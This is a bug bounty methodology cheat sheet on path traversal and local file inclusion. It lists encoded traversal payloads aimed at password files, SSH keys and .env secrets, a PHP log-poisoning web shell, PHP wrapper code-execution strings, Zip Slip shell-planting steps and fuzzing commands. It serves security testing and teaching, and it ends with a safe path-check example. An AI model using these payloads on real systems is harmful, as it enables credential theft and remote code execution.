# Path Traversal & Local File Inclusion

## Overview
Path traversal (also called directory traversal) allows attackers to read files outside the intended directory by manipulating file path parameters with `../` sequences. LFI (Local File Inclusion) allows including and executing local files.

---

## Why It Happens
- User-supplied filenames or paths concatenated directly to a base directory
- Insufficient input sanitization (only blocking `../` but not encoded variants)
- File read operations not restricted to an allowed base directory
- Archive extraction not validating file paths within the archive (Zip Slip)

---

## Testing Mindset
- Any parameter that looks like a filename, path, or template name is a candidate
- Path traversal = read unauthorized files; LFI = potentially execute them
- Encoding bypasses are essential — many filters only block literal `../`
- Target files: `/etc/passwd`, `/etc/shadow`, source code, config files, SSH keys
- Windows targets: `C:\Windows\win.ini`, `C:\inetpub\wwwroot\web.config`

---

## Where To Test
- File download endpoints: `?file=report.pdf`, `?path=docs/guide.txt`
- Template/theme selection: `?template=default`, `?theme=dark`
- Language/locale files: `?lang=en`, `?locale=fr_FR`
- Log viewer: `?log=access.log`
- Image/media inclusion: `?image=profile.jpg`
- Import/export: `?format=csv`, `?schema=template.json`
- Static file serving through the application
- Archive extraction (Zip Slip)

---

## Testing Methodology

### Step 1 — Identify File Path Parameters
Look for parameters containing:
- Filenames: `file`, `filename`, `doc`, `document`, `page`, `template`, `path`, `load`, `read`, `include`
- Paths: `dir`, `folder`, `base`, `prefix`, `root`
- Extensions in values: `?file=report.pdf`, `?page=about.html`

### Step 2 — Basic Traversal Probes
```
?file=../../../etc/passwd
?file=....//....//....//etc/passwd
?file=..%2F..%2F..%2Fetc%2Fpasswd
?file=..%252F..%252F..%252Fetc%252Fpasswd   (double URL-encoded)
?file=..%c0%af..%c0%af..%c0%afetc/passwd    (overlong UTF-8)
?file=..\/..\/..\/etc/passwd                (mixed slash)
?file=/etc/passwd                           (absolute path)
?file=....\/....\/etc/passwd
```

### Step 3 — Extension Bypass
If the app appends an extension (e.g., `.php` or `.txt`):
```
?file=../../../etc/passwd%00          (null byte — truncates extension, PHP < 5.3)
?file=../../../etc/passwd%00.jpg
?file=../../../etc/passwd/./          (trailing slash trick)
?file=../../../etc/passwd.            (trailing dot — Windows)
```

### Step 4 — Windows-Specific Traversal
```
?file=..\..\..\Windows\win.ini
?file=..%5C..%5C..%5CWindows%5Cwin.ini
?file=C:\Windows\win.ini
?file=C:/Windows/win.ini
?file=%SYSTEMROOT%\win.ini
```

### Step 5 — High-Value Target Files

**Linux:**
```
/etc/passwd          → user list (always try this first — non-sensitive but confirms traversal)
/etc/shadow          → password hashes (root only)
/etc/hosts           → internal hostnames
/proc/self/environ   → environment variables (may contain secrets)
/proc/self/cmdline   → process command line
/var/log/apache2/access.log   → logs (LFI → RCE via log poisoning)
/var/log/nginx/access.log
~/.ssh/id_rsa        → SSH private key
~/.bash_history      → command history
/app/config.py / /app/.env / /var/www/html/config.php   → source + secrets
```

**Windows:**
```
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\Users\Administrator\.ssh\id_rsa
```

### Step 6 — LFI to RCE via Log Poisoning
If you can read log files via LFI and the app is PHP:
1. Inject PHP code into a log:
   ```
   GET /<?php system($_GET['cmd']); ?> HTTP/1.1
   User-Agent: <?php system($_GET['cmd']); ?>
   ```
2. Include the log file via LFI:
   ```
   ?file=../../../var/log/apache2/access.log&cmd=id
   ```

### Step 7 — PHP Wrappers (LFI)
```
?file=php://filter/convert.base64-encode/resource=/etc/passwd
?file=php://filter/read=string.rot13/resource=/etc/passwd
?file=data://text/plain,<?php system('id');?>
?file=expect://id
?file=zip:///var/www/upload/shell.zip%23shell.php
```

### Step 8 — Zip Slip (Archive Extraction)
If the app allows ZIP upload and extracts it:
```bash
# Create a malicious ZIP with path traversal in filename
python3 -c "
import zipfile
with zipfile.ZipFile('slip.zip','w') as z:
    z.write('/dev/null', '../../var/www/html/shell.php')
    # Note: Python won't actually write traversal paths; use specialized tools
"

# Use evilarc tool:
python evilarc.py -f shell.php -o unix -d 5 -p var/www/html/ shell.zip
```

---

## Practical Test Cases

- `?file=../../../etc/passwd` — basic traversal
- `?file=..%2F..%2F..%2Fetc%2Fpasswd` — URL-encoded
- `?file=..%252F..%252F..%252Fetc%252Fpasswd` — double-encoded
- `?file=/etc/passwd` — absolute path
- `?file=....//....//....//etc/passwd` — nested traversal
- `?file=../../../proc/self/environ` — env vars
- `?file=../../../var/log/apache2/access.log` — log file (LFI → RCE)
- `?template=../../../etc/passwd` on template parameter
- `?lang=../../../etc/passwd` on language selector
- PHP wrapper: `?file=php://filter/convert.base64-encode/resource=/etc/passwd`
- Upload ZIP with traversal path → extracted to web root?

---

## Burp Suite Testing

- **Scanner**: active scan detects path traversal automatically
- **Repeater**: test encoding variants manually
- **Intruder**: fuzz with path traversal wordlist:
  ```
  SecLists/Fuzzing/LFI/LFI-Jhaddix.txt
  SecLists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt
  ```

---

## Automation Ideas

```bash
# ffuf with LFI wordlist
ffuf -u "https://target.com/api/file?path=FUZZ" \
  -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
  -mc 200 -fw 0

# Nuclei
nuclei -u https://target.com -t vulnerabilities/file-inclusion/

# dotdotpwn
dotdotpwn -m http -h target.com -o unix -t 1000
```

---

## Common Developer Mistakes

- `base_dir + user_input` without `realpath()` check
- Only filtering literal `../` but not encoded forms
- Using `basename()` but applying it to the wrong part of the path
- Not checking that the resolved absolute path starts with the allowed base directory:
  ```php
  // Correct check:
  $path = realpath($base_dir . $user_input);
  if (strpos($path, $base_dir) !== 0) { die("Access denied"); }
  ```
- Archive extraction without stripping or validating filenames within the archive

---

## Real Bug Bounty Scenarios

- **Log/template path traversal**: `?template=../../../etc/passwd` → app reads template file, falls back to displaying raw content on parse error → `/etc/passwd` displayed
- **LFI → source code**: `?file=../config/database.php` → base64 decoded via PHP wrapper → DB credentials
- **Zip Slip**: bulk document import ZIP → malicious file extracted to `../../../var/www/html/backdoor.php` → webshell
- **proc/self/environ**: `?file=../../../proc/self/environ` → reveals `SECRET_KEY=xxx` environment variable

---

## Chaining Opportunities

- **Path Traversal + Information Disclosure**: read config files, `.env`
- **LFI + Log Poisoning → RCE**
- **LFI + PHP wrappers → Source Code Disclosure → deeper vulnerabilities**
- **Zip Slip + File Upload → RCE**
- **Path Traversal + SSRF**: read cloud metadata files if mapped as filesystem paths

---

## Reporting Notes

- **Impact**: file read (sensitive config, credentials); potential RCE via LFI
- **Evidence**: show `passwd` file or config file contents in response; for LFI RCE show command output
- **Severity**: P1 for RCE; P2 for credential file read; P3 for non-sensitive file read confirming traversal
